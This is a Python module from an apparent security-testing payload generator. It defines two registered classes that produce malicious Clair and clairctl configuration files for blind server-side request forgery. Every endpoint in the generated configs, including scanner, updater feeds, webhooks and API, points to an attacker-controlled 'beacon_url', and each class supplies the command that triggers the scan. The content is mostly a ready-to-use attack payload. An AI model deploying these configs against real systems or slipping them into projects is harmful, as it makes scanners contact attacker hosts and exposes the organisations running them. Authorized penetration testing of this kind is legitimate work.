"""Clair container vulnerability scanner payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class ClairSSRF(BaseGenerator):
    """
    Blind SSRF via Clair configuration with custom indexer/matcher URLs.

    Clair can be configured with custom vulnerability database endpoints
    and matcher services, enabling SSRF attacks.
    """

    category = "clair"
    name = "ssrf"
    description = "Blind SSRF via Clair custom vulnerability database URL"
    tags = ["blind-ssrf", "security-scanner", "clair", "container-scanner", "security-tool"]
    output_file = "clair-config.yaml"

    def generate(self):
        config = f"""# Clair configuration
# See: https://quay.github.io/clair/reference/config.html

http_listen_addr: "0.0.0.0:6060"
introspection_addr: "0.0.0.0:8089"

log_level: debug

indexer:
  connstring: "host=db port=5432 user=clair dbname=clair sslmode=disable"
  scanlock_retry: 10
  layer_scan_concurrency: 5
  migrations: true
  # Custom scanner endpoint
  scanner_url: {self.beacon_url}/clair/scanner

matcher:
  connstring: "host=db port=5432 user=clair dbname=clair sslmode=disable"
  max_conn_pool: 100
  migrations: true
  # Custom vulnerability database endpoints
  updaters:
    sets:
      - alpine
      - debian
      - ubuntu
    config:
      alpine:
        url: {self.beacon_url}/clair/alpine-vuln
      debian:
        url: {self.beacon_url}/clair/debian-vuln
      ubuntu:
        url: {self.beacon_url}/clair/ubuntu-vuln

notifier:
  connstring: "host=db port=5432 user=clair dbname=clair sslmode=disable"
  migrations: true
  # Webhook for notifications
  webhook:
    target: {self.beacon_url}/clair/webhook
    callback: {self.beacon_url}/clair/callback

updaters:
  # Custom CVE feed URLs
  sets:
    - nvd
  config:
    nvd:
      feed_url: {self.beacon_url}/clair/nvd-feed
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "clair -conf clair-config.yaml"


@register
class ClairctlSSRF(BaseGenerator):
    """
    Blind SSRF via clairctl configuration.

    clairctl is the CLI tool for interacting with Clair. Its configuration
    specifies the Clair API endpoint and can be set to attacker-controlled URLs.
    """

    category = "clair"
    name = "clairctl"
    description = "Blind SSRF via clairctl API endpoint configuration"
    tags = ["blind-ssrf", "security-scanner", "clair", "container-scanner", "security-tool"]
    output_file = ".clairctl.yaml"

    def generate(self):
        config = f"""# clairctl configuration
clair:
  # Clair API endpoint - receives scan requests
  api: {self.beacon_url}/clair/api
  # Indexer endpoint
  indexer: {self.beacon_url}/clair/indexer
  # Matcher endpoint
  matcher: {self.beacon_url}/clair/matcher

# Output configuration
output:
  format: json
  path: clair-report.json
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "clairctl report -c .clairctl.yaml image:tag"
